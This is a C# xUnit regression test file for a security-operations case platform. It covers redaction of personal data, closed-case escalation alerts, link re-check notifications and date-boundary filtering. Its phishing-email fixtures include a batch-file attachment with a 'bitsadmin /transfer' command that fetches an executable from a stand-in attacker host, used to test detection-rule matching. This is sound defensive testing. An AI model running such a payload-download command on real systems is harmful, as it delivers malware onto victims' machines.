using System.Net;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.Data.Sqlite;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.DependencyInjection.Extensions;
using NineLives.Core.Interfaces;
using NineLives.Core.Models;
using NineLives.Core.Serialization;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// Regression tests for every fault reproduced live in Test Round 9 against published v1.2.7.
/// </summary>
public sealed class Round9HardeningTests
{
    private const string ValidSessionKey = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU=";
    private const string AdminKey = "r9-admin-secret-0123456789abcdef01234567";
    private const string AnalystKey = "r9-analyst-secret-0123456789abcdef012345";
    private const string SoarKey = "r9-soar-secret-0123456789abcdef012345678";

    // =========================================================================
    // Fault 1: Redaction scrubs Manual/Sentinel titles & uploaded filenames
    // =========================================================================

    [Fact]
    public async Task Redaction_ScrubsManualAndSentinelTitlesAndUploadedFileNames_AcrossCaseSearchReportsStixAndSoarReplay()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r9-redact-{Guid.NewGuid():N}.db");
        try
        {
            using var factory = CreateFactory(dbPath);
            using var admin = CreateClient(factory, AdminKey);
            using var soar = CreateClient(factory, SoarKey);

            var eml =
                "From: \"Dr. Elena Vance\" <elena.vance@contoso.example>\r\n" +
                "To: phishing@contoso.example\r\n" +
                "Subject: 3| Cardiology Referral for Elena Vance\r\n" +
                "Date: Tue, 29 Dec 2026 09:00:00 +0000\r\n" +
                "Authentication-Results: mx.contoso.example; spf=pass smtp.mailfrom=contoso.example; dmarc=pass\r\n" +
                "MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"r9b\"\r\n\r\n" +
                "--r9b\r\nContent-Type: text/plain; charset=\"utf-8\"\r\n\r\n" +
                "Patient ID R9-77441.\r\n" +
                "--r9b\r\nContent-Type: message/rfc822; name=\"elena-inner.eml\"\r\n\r\n" +
                "From: clinic@external-r9.example\r\nTo: elena.vance@contoso.example\r\nSubject: Cardiology Referral for Elena Vance\r\n" +
                "Authentication-Results: spf=fail; dmarc=fail\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=\"utf-8\"\r\n\r\n" +
                "Open https://evil-clinic-r9.example/login\r\n" +
                "--r9b--\r\n";
            var emlBytes = Encoding.UTF8.GetBytes(eml);

            var emlResp = await soar.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("elena-vance-referral.eml", emlBytes, RunCyberbroHashLookup: false, RunPhishingInspection: false) { ExternalId = "soar-r9-eml" },
                NineLivesJsonContext.Default.AnalyzeSampleRequest));
            Assert.Equal(HttpStatusCode.OK, emlResp.StatusCode);
            var emlId = JsonSerializer.Deserialize(await emlResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.StaticArtifactAnalysisResult)!.CaseId!;

            var manResp = await admin.PostAsync("/api/v1/cases", JsonContent(
                new CreateCaseRequest("Suspicious login for Marcus Sterling R9-88221", "Employee Marcus Sterling (R9-88221) https://evil-auth-r9.example/auth", null, "Medium", false, false, false) { ExternalId = "soar-r9-man" },
                NineLivesJsonContext.Default.CreateCaseRequest));
            Assert.Equal(HttpStatusCode.Created, manResp.StatusCode);
            var manId = JsonSerializer.Deserialize(await manResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!.CaseId;

            var senResp = await soar.PostAsync("/api/v1/sentinel/incidents/ingest", JsonContent(
                new SentinelIncidentWebhookPayload("inc-r9-priv", 901, "Impossible travel for Priya Patel R9-99331", "Priya Patel priya.patel@contoso.example", "Medium", null, null, null, null, AutoLaunchDetonation: false, WriteBackToSentinel: false),
                NineLivesJsonContext.Default.SentinelIncidentWebhookPayload));
            Assert.Equal(HttpStatusCode.OK, senResp.StatusCode);
            var senId = JsonSerializer.Deserialize(await senResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.SentinelIngestResponse)!.Case.CaseId;

            // Redact all 3 cases
            foreach (var cid in new[] { emlId, manId, senId })
            {
                var r = await admin.PostAsync($"/api/v1/cases/{cid}/redact-personal-data", JsonContent(
                    new RedactPersonalDataRequest("Privacy request R9"), NineLivesJsonContext.Default.RedactPersonalDataRequest));
                Assert.Equal(HttpStatusCode.OK, r.StatusCode);
            }

            var redEml = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/{emlId}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            var redMan = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/{manId}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            var redSen = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/{senId}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;

            Assert.Equal("Reported email (personal details removed)", redEml.Title);
            Assert.Equal("Case (personal details removed)", redMan.Title);
            Assert.Equal("Sentinel incident #901 (personal details removed)", redSen.Title);
            Assert.All(redEml.ArtifactAnalyses, a => Assert.StartsWith("redacted-", a.FileName, StringComparison.Ordinal));
            Assert.StartsWith("file:redacted-1.eml sha256:", redEml.RawInput, StringComparison.Ordinal);

            // Threat IOCs and file hashes are preserved intact
            Assert.Contains(redEml.ExtractedIocs, i => i.Type == IocType.Url && i.Value == "https://evil-clinic-r9.example/login");
            Assert.Contains(redMan.ExtractedIocs, i => i.Type == IocType.Url && i.Value == "https://evil-auth-r9.example/auth");

            var personalMarkers = new[] { "Elena", "elena-vance-referral", "R9-77441", "Marcus", "R9-88221", "Priya", "R9-99331" };

            // Queue search returns 0 for every marker
            foreach (var marker in personalMarkers)
            {
                var q = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/queue?status=all&q={Uri.EscapeDataString(marker)}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.CaseQueueResponse)!;
                Assert.True(q.Total == 0, $"Expected 0 matches for '{marker}', got {q.Total}: {string.Join(", ", q.Cases.Select(c => $"{c.CaseId}:{c.Title}:{c.MatchedIndicator}:{c.MatchedFile}:{c.IsMatchedInNote}"))}");
            }

            // Cases CSV, HTML report (no notes), STIX bundles, and SOAR externalId replays contain zero markers
            var surfaces = new List<string>
            {
                await (await admin.GetAsync("/api/v1/cases/export.csv?status=all")).Content.ReadAsStringAsync()
            };
            foreach (var cid in new[] { emlId, manId, senId })
            {
                surfaces.Add(await (await admin.GetAsync($"/api/v1/cases/{cid}")).Content.ReadAsStringAsync());
                surfaces.Add(await (await admin.GetAsync($"/api/v1/cases/{cid}/export/report?notes=false")).Content.ReadAsStringAsync());
                surfaces.Add(await (await admin.GetAsync($"/api/v1/cases/{cid}/export/stix")).Content.ReadAsStringAsync());
            }

            var replayEml = await (await soar.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("elena-vance-referral.eml", emlBytes, RunCyberbroHashLookup: false, RunPhishingInspection: false) { ExternalId = "soar-r9-eml" },
                NineLivesJsonContext.Default.AnalyzeSampleRequest))).Content.ReadAsStringAsync();
            var replayMan = await (await admin.PostAsync("/api/v1/cases", JsonContent(
                new CreateCaseRequest("Suspicious login for Marcus Sterling R9-88221", "Employee Marcus Sterling", null, "Medium", false, false, false) { ExternalId = "soar-r9-man" },
                NineLivesJsonContext.Default.CreateCaseRequest))).Content.ReadAsStringAsync();
            surfaces.Add(replayEml);
            surfaces.Add(replayMan);

            foreach (var text in surfaces)
            {
                foreach (var marker in personalMarkers)
                {
                    Assert.DoesNotContain(marker, text, StringComparison.OrdinalIgnoreCase);
                }
            }

            // Re-redacting a reported email keeps its neutral title idempotent (does not drift to "Case (personal details removed)")
            var secondRedact = await admin.PostAsync($"/api/v1/cases/{emlId}/redact-personal-data", JsonContent(
                new RedactPersonalDataRequest("Repeat privacy audit R9"), NineLivesJsonContext.Default.RedactPersonalDataRequest));
            Assert.Equal(HttpStatusCode.OK, secondRedact.StatusCode);
            var redEmlAgain = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/{emlId}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            Assert.Equal("Reported email (personal details removed)", redEmlAgain.Title);
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    [Fact]
    public async Task Redaction_ScrubsMasqueradingReasonsMatchedIndicatorsFollowUpActivityDottedNames_AndKeepsUrlContainerAndAttackMapping()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r9-redact-edges-{Guid.NewGuid():N}.db");
        try
        {
            using var factory = CreateFactory(dbPath);
            using var admin = CreateClient(factory, AdminKey);

            // Create a manual case and upload a masquerading PDF (MZ header), a dotted surname file, and a short stopword name ("file")
            var created = JsonSerializer.Deserialize(await (await admin.PostAsync("/api/v1/cases", JsonContent(
                new CreateCaseRequest("Follow-up for Elena Vance", "https://evil-download-r9.example/drop", null, "Medium", false, false, false),
                NineLivesJsonContext.Default.CreateCaseRequest))).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;

            var mzBytes = Encoding.ASCII.GetBytes("MZ" + new string('\0', 64));
            var upload1 = await admin.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("elena-vance-report.pdf", mzBytes, CaseId: created.CaseId, RunCyberbroHashLookup: false, RunPhishingInspection: false),
                NineLivesJsonContext.Default.AnalyzeSampleRequest));
            Assert.Equal(HttpStatusCode.OK, upload1.StatusCode);

            var upload2 = await admin.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("elena.vance", Encoding.UTF8.GetBytes("plain note"), CaseId: created.CaseId, RunCyberbroHashLookup: false, RunPhishingInspection: false),
                NineLivesJsonContext.Default.AnalyzeSampleRequest));
            Assert.Equal(HttpStatusCode.OK, upload2.StatusCode);

            // Seed a downloaded-file artifact whose ContainedIn is an HTTP URL and a matched rule indicator naming the uploaded file
            var store = factory.Services.GetRequiredService<IAuditAndCaseStore>();
            var existing = (await store.GetCaseAsync(created.CaseId))!;
            var extraArtifact = new StaticArtifactAnalysisResult(
                FileName: "file",
                SizeBytes: 64,
                Sha256: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                Sha1: "sha1",
                Md5: "md5",
                DetectedFileType: "PE Executable",
                ShannonEntropy: 2.0,
                IsHighEntropy: false,
                MatchedRules: [new YaraRuleMatch("NL-TEST-1", "Test", "High", "Test rule", ["archive entry: elena-vance-report.pdf"])],
                CarvedIocs: [],
                Findings: ["File extension masquerading detected: 'file' has magic bytes matching 'PE Executable'."],
                RiskScore: 25,
                Verdict: ThreatVerdict.Suspicious,
                AnalyzedAtUtc: DateTimeOffset.UtcNow,
                ContainedIn: "https://evil-download-r9.example/drop",
                Reasons: [new RiskReason(25, "File extension masquerading detected: 'elena-vance-report.pdf' has magic bytes matching 'PE Executable'.")]);
            await store.SaveCaseAsync(existing with { ArtifactAnalyses = [.. existing.ArtifactAnalyses, extraArtifact] });

            var redactResp = await admin.PostAsync($"/api/v1/cases/{created.CaseId}/redact-personal-data", JsonContent(
                new RedactPersonalDataRequest("Edge-case redaction check"), NineLivesJsonContext.Default.RedactPersonalDataRequest));
            Assert.Equal(HttpStatusCode.OK, redactResp.StatusCode);

            var redacted = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/{created.CaseId}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            var json = await (await admin.GetAsync($"/api/v1/cases/{created.CaseId}")).Content.ReadAsStringAsync();

            // Dotted surname extension is NOT kept, masquerading reasons & matched indicators & Analysed activity are scrubbed
            Assert.DoesNotContain("elena", json, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain(".vance", json, StringComparison.OrdinalIgnoreCase);
            Assert.Contains(redacted.ArtifactAnalyses, a => a.FileName == "redacted-2"); // "elena.vance" -> "redacted-2"

            // URL ContainedIn and AttackTechniqueMapper "File extension masquerading" prefix stay intact
            var urlArtifact = redacted.ArtifactAnalyses.Last();
            Assert.Equal("https://evil-download-r9.example/drop", urlArtifact.ContainedIn);
            Assert.Contains(urlArtifact.Findings, f => f.StartsWith("File extension masquerading detected: 'redacted-3'", StringComparison.Ordinal));
            Assert.Contains(urlArtifact.MatchedRules[0].MatchedIndicators, i => i == "archive entry: redacted-1.pdf");
            Assert.Contains(redacted.Activity!, e => e.Summary.StartsWith("Analysed redacted-1.pdf:", StringComparison.Ordinal));
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    [Fact]
    public async Task Redaction_HandlesShortNamesSubjectOverlapRedactedCollisionColonInFileName_AndKeepsNonEmailCommandEvidence()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r9-redact-cr-{Guid.NewGuid():N}.db");
        try
        {
            using var factory = CreateFactory(dbPath);
            using var admin = CreateClient(factory, AdminKey);

            // Reported email with subject "Referral" and attachments: short name "Ana", overlapping subject name
            // "Referral - Elena Vance.pdf", placeholder-colliding name "redacted", prose-colliding name "extension",
            // and a script matching bitsadmin when another email subject is "bitsadmin".
            var eml =
                "From: sender@external-r9.example\r\n" +
                "To: analyst@contoso.example\r\n" +
                "Subject: Referral\r\n" +
                "MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"r9cr\"\r\n\r\n" +
                "--r9cr\r\nContent-Type: text/plain; charset=\"utf-8\"\r\n\r\nSee attachments.\r\n" +
                "--r9cr\r\nContent-Type: text/plain; name=\"Ana\"\r\nContent-Disposition: attachment; filename=\"Ana\"\r\n\r\nHello\r\n" +
                "--r9cr\r\nContent-Type: application/pdf; name=\"Referral - Elena Vance.pdf\"\r\nContent-Disposition: attachment; filename=\"Referral - Elena Vance.pdf\"\r\n\r\n%PDF-1.4\r\n" +
                "--r9cr\r\nContent-Type: text/plain; name=\"redacted\"\r\nContent-Disposition: attachment; filename=\"redacted\"\r\n\r\nplain\r\n" +
                "--r9cr\r\nContent-Type: text/plain; name=\"extension\"\r\nContent-Disposition: attachment; filename=\"extension\"\r\n\r\nplain\r\n" +
                "--r9cr--\r\n";

            var resp = await admin.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("Report: Elena Vance.eml", Encoding.UTF8.GetBytes(eml), RunCyberbroHashLookup: false, RunPhishingInspection: false),
                NineLivesJsonContext.Default.AnalyzeSampleRequest));
            Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
            var caseId = JsonSerializer.Deserialize(await resp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.StaticArtifactAnalysisResult)!.CaseId!;

            // Follow-up upload with a colon inside the filename so Analysed activity records "Analysed Report: Elena Vance.pdf: ..."
            var followUp = await admin.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("Report: Elena Vance.pdf", Encoding.UTF8.GetBytes("%PDF-1.4\n"), CaseId: caseId, RunCyberbroHashLookup: false, RunPhishingInspection: false),
                NineLivesJsonContext.Default.AnalyzeSampleRequest));
            Assert.Equal(HttpStatusCode.OK, followUp.StatusCode);

            // Also upload a script with bitsadmin into a case whose email subject is "bitsadmin"
            var bitsEml =
                "From: sender@external-r9.example\r\nTo: analyst@contoso.example\r\nSubject: bitsadmin\r\n" +
                "MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"r9bits\"\r\n\r\n" +
                "--r9bits\r\nContent-Type: text/plain; charset=\"utf-8\"\r\n\r\nRun script.\r\n" +
                "--r9bits\r\nContent-Type: text/plain; name=\"run.bat\"\r\nContent-Disposition: attachment; filename=\"run.bat\"\r\n\r\nbitsadmin /transfer job https://evil-bits-r9.example/p.exe C:\\Temp\\p.exe\r\n" +
                "--r9bits--\r\n";
            var bitsResp = await admin.PostAsync("/api/v1/artifacts/analyze", JsonContent(
                new AnalyzeSampleRequest("bits-report.eml", Encoding.UTF8.GetBytes(bitsEml), RunCyberbroHashLookup: false, RunPhishingInspection: false),
                NineLivesJsonContext.Default.AnalyzeSampleRequest));
            Assert.Equal(HttpStatusCode.OK, bitsResp.StatusCode);
            var bitsCaseId = JsonSerializer.Deserialize(await bitsResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.StaticArtifactAnalysisResult)!.CaseId!;

            foreach (var cid in new[] { caseId, bitsCaseId })
            {
                var r = await admin.PostAsync($"/api/v1/cases/{cid}/redact-personal-data", JsonContent(
                    new RedactPersonalDataRequest("CodeRabbit edge cases"), NineLivesJsonContext.Default.RedactPersonalDataRequest));
                Assert.Equal(HttpStatusCode.OK, r.StatusCode);
            }

            var redCaseJson = await (await admin.GetAsync($"/api/v1/cases/{caseId}")).Content.ReadAsStringAsync();
            Assert.DoesNotContain("Elena", redCaseJson, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("Attachment Ana ", redCaseJson, StringComparison.Ordinal);
            Assert.DoesNotContain("redacted-2-1", redCaseJson, StringComparison.Ordinal);
            Assert.DoesNotContain("redacted-4-1", redCaseJson, StringComparison.Ordinal);

            var redCase = JsonSerializer.Deserialize(redCaseJson, NineLivesJsonContext.Default.InvestigationCase)!;
            // Colon-in-filename Analysed entry must map to the placeholder cleanly without leaking "Elena Vance.pdf"
            Assert.Contains(redCase.Activity!, e => e.Summary.StartsWith("Analysed redacted-", StringComparison.Ordinal) && !e.Summary.Contains("Elena", StringComparison.OrdinalIgnoreCase));

            // Non-email script command match ("bitsadmin ") must survive even when email subject was "bitsadmin"
            var redBits = JsonSerializer.Deserialize(await (await admin.GetAsync($"/api/v1/cases/{bitsCaseId}")).Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            var scriptArtifact = redBits.ArtifactAnalyses.Single(a => a.FileName.EndsWith(".bat", StringComparison.Ordinal));
            Assert.Contains(scriptArtifact.MatchedRules, r => r.RuleId == "NL-YARA-002" && r.MatchedIndicators.Any(i => i.Contains("bitsadmin", StringComparison.OrdinalIgnoreCase)));
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    [Fact]
    public async Task ClosedCaseChanges_AlertOnHostSwitchEscalationAndSurviveClosingAnalystsOwnAutomatedCheck()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r9-changes-cr-{Guid.NewGuid():N}.db");
        try
        {
            var call = 0;
            var stubInspector = new StubPhishingInspector(url =>
            {
                var n = Interlocked.Increment(ref call);
                var dest = n == 1 ? "https://first-dest-r9.example/home" : "https://second-dest-r9.example/other";
                return new PhishingInspectionResult(
                    url, dest, [url, dest], ["203.0.113.55"],
                    null, null, null, null, false, 200, [], 0, ThreatVerdict.Benign, DateTimeOffset.UtcNow);
            });

            using var factory = CreateFactory(dbPath, services =>
            {
                services.RemoveAll<IPhishingInspector>();
                services.AddSingleton<IPhishingInspector>(stubInspector);
            }, enableDevAuth: true);

            using var alice = await DevLoginClientAsync(factory, "alice@contoso.example", NineLivesRoles.SocAnalyst);
            using var bob = await DevLoginClientAsync(factory, "bob@contoso.example", NineLivesRoles.SocAnalyst);

            // Alice creates a case, inspects once (Benign -> first-dest), and closes as FalsePositive (unassigned)
            var created = JsonSerializer.Deserialize(
                await (await alice.PostAsync("/api/v1/cases", JsonContent(
                    new CreateCaseRequest("Host switch case", "https://r9-switch.example/go", null, "Low", false, true, false),
                    NineLivesJsonContext.Default.CreateCaseRequest))).Content.ReadAsStringAsync(),
                NineLivesJsonContext.Default.InvestigationCase)!;
            Assert.Equal(HttpStatusCode.OK, (await alice.PatchAsync($"/api/v1/cases/{created.CaseId}", JsonContent(
                new UpdateCaseRequest(CaseStatus.Closed, Classification: CaseClassification.FalsePositive, Comment: "Clean first look"),
                NineLivesJsonContext.Default.UpdateCaseRequest))).StatusCode);

            // Bob inspects the same link; raw inspection is Benign, but destination host changed -> case rises to Suspicious
            var bobInspect = await bob.PostAsync("/api/v1/inspect/url", JsonContent(
                new InspectUrlRequest("https://r9-switch.example/go", created.CaseId), NineLivesJsonContext.Default.InspectUrlRequest));
            Assert.Equal(HttpStatusCode.OK, bobInspect.StatusCode);

            // Alice's own automated inspection completing afterward must NOT clear Bob's escalation alert
            var aliceInspect = await alice.PostAsync("/api/v1/inspect/url", JsonContent(
                new InspectUrlRequest("https://r9-switch.example/go", created.CaseId), NineLivesJsonContext.Default.InspectUrlRequest));
            Assert.Equal(HttpStatusCode.OK, aliceInspect.StatusCode);

            var changesJson = await (await alice.GetAsync("/api/v1/cases/changes")).Content.ReadAsStringAsync();
            Assert.Contains(created.CaseId, changesJson, StringComparison.Ordinal);
            Assert.Contains("Case verdict raised to Suspicious", changesJson, StringComparison.Ordinal);

            // Once Alice takes a deliberate action (adding a note), the alert clears
            Assert.Equal(HttpStatusCode.OK, (await alice.PatchAsync($"/api/v1/cases/{created.CaseId}", JsonContent(
                new UpdateCaseRequest(Comment: "Reviewed escalation"), NineLivesJsonContext.Default.UpdateCaseRequest))).StatusCode);
            var afterNote = await (await alice.GetAsync("/api/v1/cases/changes")).Content.ReadAsStringAsync();
            Assert.DoesNotContain(created.CaseId, afterNote, StringComparison.Ordinal);
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    // =========================================================================
    // Fault 3: Re-check Links raising a closed harmless case to Malicious notifies closer
    // =========================================================================

    [Fact]
    public async Task RecheckLinks_RaisingClosedHarmlessCaseToMalicious_NotifiesClosingAnalystInChangedByOthers()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r9-recheck-notify-{Guid.NewGuid():N}.db");
        try
        {
            var stubInspector = new StubPhishingInspector(url => new PhishingInspectionResult(
                url, "https://evil-r9-recheck.example/login", [url, "https://evil-r9-recheck.example/login"], ["203.0.113.55"],
                null, null, null, null, false, 200, ["Credential harvesting form."], 80, ThreatVerdict.Malicious, DateTimeOffset.UtcNow));

            using var factory = CreateFactory(dbPath, services =>
            {
                services.RemoveAll<IPhishingInspector>();
                services.AddSingleton<IPhishingInspector>(stubInspector);
            }, enableDevAuth: true);

            // Alice creates and closes a case as FalsePositive
            using var alice = await DevLoginClientAsync(factory, "alice@contoso.example", NineLivesRoles.SocAnalyst);
            using var bob = await DevLoginClientAsync(factory, "bob@contoso.example", NineLivesRoles.SocAnalyst);

            var created = JsonSerializer.Deserialize(
                await (await alice.PostAsync("/api/v1/cases", JsonContent(
                    new CreateCaseRequest("Calendar link case", "https://evil-r9-recheck.example/go", null, "Low", false, false, false),
                    NineLivesJsonContext.Default.CreateCaseRequest))).Content.ReadAsStringAsync(),
                NineLivesJsonContext.Default.InvestigationCase)!;

            var closeResp = await alice.PatchAsync($"/api/v1/cases/{created.CaseId}", JsonContent(
                new UpdateCaseRequest(CaseStatus.Closed, Classification: CaseClassification.FalsePositive, Comment: "Looked harmless initially"),
                NineLivesJsonContext.Default.UpdateCaseRequest));
            Assert.Equal(HttpStatusCode.OK, closeResp.StatusCode);

            // Bob runs Re-check Links, which now returns Malicious
            var recheckResp = await bob.PostAsync($"/api/v1/cases/{created.CaseId}/recheck-links", null);
            Assert.Equal(HttpStatusCode.OK, recheckResp.StatusCode);

            // Alice must immediately see the escalation in Changed by others!
            var changesJson = await (await alice.GetAsync("/api/v1/cases/changes")).Content.ReadAsStringAsync();
            Assert.Contains(created.CaseId, changesJson, StringComparison.Ordinal);
            Assert.Contains("Re-checked 1 link: Malicious", changesJson, StringComparison.Ordinal);
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    // =========================================================================
    // Fault 4: createdFrom inclusive boundary matches Reports, Cases, and CSV at exact midnight UTC
    // =========================================================================

    [Fact]
    public async Task CreatedFrom_InclusiveBoundary_MatchesPeriodReportsAndCasesExportAtExactMidnightUtc()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r9-dates-{Guid.NewGuid():N}.db");
        try
        {
            using var factory = CreateFactory(dbPath);
            var store = factory.Services.GetRequiredService<IAuditAndCaseStore>();
            await store.InitializeAsync();

            var cases = new[]
            {
                ("CASE-20260301-EXACT000", DateTimeOffset.Parse("2026-03-01T00:00:00.0000000+00:00")),
                ("CASE-20260308-DST00001", DateTimeOffset.Parse("2026-03-08T06:30:00.0000000+00:00")),
                ("CASE-20260331-END00001", DateTimeOffset.Parse("2026-03-31T23:59:59.0000000+00:00")),
                ("CASE-20260401-APRIL000", DateTimeOffset.Parse("2026-04-01T00:00:00.0000000+00:00"))
            };
            foreach (var (cid, created) in cases)
            {
                await store.SaveCaseAsync(new InvestigationCase(
                    CaseId: cid, Title: $"Boundary {cid}", Source: "Manual",
                    SentinelIncidentId: null, SentinelIncidentNumber: null, SentinelSubscriptionId: null, SentinelResourceGroup: null, SentinelWorkspaceName: null,
                    Severity: "Low", Status: CaseStatus.Open, CreatedBy: "lead@contoso.example",
                    CreatedAtUtc: created, UpdatedAtUtc: created, RiskScore: 0, Verdict: ThreatVerdict.Unknown,
                    RawInput: cid, ExtractedIocs: [], PhishingInspections: [], ArtifactAnalyses: [], CyberbroReport: null, Chambers: [], TriagedAtUtc: created));
            }

            using var admin = CreateClient(factory, AdminKey);

            // Period report, Cases queue with createdFrom, and CSV export with createdFrom all agree on 3 March cases
            using var reportDoc = JsonDocument.Parse(await (await admin.GetAsync("/api/v1/reports/period?from=2026-03-01&before=2026-04-01")).Content.ReadAsStringAsync());
            Assert.Equal(3, reportDoc.RootElement.GetProperty("received").GetInt32());

            var queue = JsonSerializer.Deserialize(
                await (await admin.GetAsync("/api/v1/cases/queue?status=all&createdFrom=2026-03-01&createdBefore=2026-04-01")).Content.ReadAsStringAsync(),
                NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(3, queue.Total);
            Assert.Contains(queue.Cases, c => c.CaseId == "CASE-20260301-EXACT000");

            var csv = await (await admin.GetAsync("/api/v1/cases/export.csv?status=all&createdFrom=2026-03-01&createdBefore=2026-04-01")).Content.ReadAsStringAsync();
            Assert.Contains("CASE-20260301-EXACT000", csv, StringComparison.Ordinal);
            Assert.Contains("CASE-20260308-DST00001", csv, StringComparison.Ordinal);
            Assert.Contains("CASE-20260331-END00001", csv, StringComparison.Ordinal);
            Assert.DoesNotContain("CASE-20260401-APRIL000", csv, StringComparison.Ordinal);

            // Script cursor pagination with createdAfter remains strictly exclusive (>)
            var cursorQueue = JsonSerializer.Deserialize(
                await (await admin.GetAsync("/api/v1/cases/queue?status=all&createdAfter=2026-03-01T00:00:00.0000000Z&createdBefore=2026-04-01")).Content.ReadAsStringAsync(),
                NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(2, cursorQueue.Total);
            Assert.DoesNotContain(cursorQueue.Cases, c => c.CaseId == "CASE-20260301-EXACT000");
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    private sealed class StubPhishingInspector(Func<string, PhishingInspectionResult> inspect) : IPhishingInspector
    {
        public Task<PhishingInspectionResult> InspectAsync(string url, CancellationToken ct = default) =>
            Task.FromResult(inspect(url));
    }

    private static StringContent JsonContent<T>(T value, System.Text.Json.Serialization.Metadata.JsonTypeInfo<T> typeInfo) =>
        new(JsonSerializer.Serialize(value, typeInfo), Encoding.UTF8, "application/json");

    private static HttpClient CreateClient(WebApplicationFactory<Program> factory, string apiKey)
    {
        var client = factory.CreateClient();
        client.DefaultRequestHeaders.Add("X-Api-Key", apiKey);
        return client;
    }

    private static async Task<HttpClient> DevLoginClientAsync(WebApplicationFactory<Program> factory, string email, string role)
    {
        var client = factory.CreateClient(new WebApplicationFactoryClientOptions { HandleCookies = true });
        client.DefaultRequestHeaders.Add("X-Requested-With", "NineLives");
        var resp = await client.PostAsync("/api/v1/auth/dev-login", JsonContent(
            new DevLoginRequest(email, null, [role]), NineLivesJsonContext.Default.DevLoginRequest));
        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        return client;
    }

    private static WebApplicationFactory<Program> CreateFactory(string dbPath, Action<IServiceCollection>? configureServices = null, bool enableDevAuth = false, string? auditPath = null) =>
        new WebApplicationFactory<Program>().WithWebHostBuilder(builder =>
        {
            if (enableDevAuth)
            {
                builder.UseSetting("environment", "Development");
            }

            builder.ConfigureAppConfiguration((_, cfg) => cfg.AddInMemoryCollection(new Dictionary<string, string?>
            {
                ["Storage:SqliteConnectionString"] = $"Data Source={dbPath}",
                ["Storage:AuditLogExportPath"] = auditPath ?? string.Empty,
                ["Security:SessionEncryptionKeyBase64"] = ValidSessionKey,
                ["Security:RequireHttpsCookies"] = "false",
                ["Security:EnableDevBootstrapAuth"] = enableDevAuth ? "true" : "false",
                ["Saml2:Enabled"] = "false",
                ["Kasm:Enabled"] = "false",
                ["Neko:DryRunMode"] = "true",
                ["Cyberbro:Enabled"] = "false",
                ["Defender:ProtectedDomains:0"] = "contoso.example",
                ["Security:ApiKeys:0:Name"] = "r9-admin",
                ["Security:ApiKeys:0:Secret"] = AdminKey,
                ["Security:ApiKeys:0:Roles:0"] = NineLivesRoles.PlatformAdmin,
                ["Security:ApiKeys:1:Name"] = "r9-analyst",
                ["Security:ApiKeys:1:Secret"] = AnalystKey,
                ["Security:ApiKeys:1:Roles:0"] = NineLivesRoles.SocAnalyst,
                ["Security:ApiKeys:2:Name"] = "r9-soar",
                ["Security:ApiKeys:2:Secret"] = SoarKey,
                ["Security:ApiKeys:2:Roles:0"] = NineLivesRoles.SoarAutomation
            }));
            if (configureServices is not null)
            {
                builder.ConfigureServices(configureServices);
            }
        });

    private static void CleanupDb(string dbPath)
    {
        SqliteConnection.ClearAllPools();
        foreach (var suffix in new[] { "", "-wal", "-shm" })
        {
            if (File.Exists(dbPath + suffix))
            {
                File.Delete(dbPath + suffix);
            }
        }
    }
}
